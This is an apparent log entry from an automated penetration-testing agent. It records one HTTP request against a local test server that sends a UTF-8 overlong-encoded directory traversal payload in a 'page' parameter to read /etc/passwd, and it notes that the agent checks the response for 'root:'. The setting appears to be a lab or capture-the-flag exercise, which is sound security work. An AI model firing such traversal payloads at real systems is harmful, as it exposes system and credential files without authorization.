# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_identifier":"page_utf8_overlong_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"page=..%c0%af..%c0%af..%c0%af..%c0%af..%c0%af..%c0%afetc%c0%afpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"identifier":"page_utf8_bypass_test","next_movements":[{"id":"page_bypass_remaining","op":"doing"}]}
```

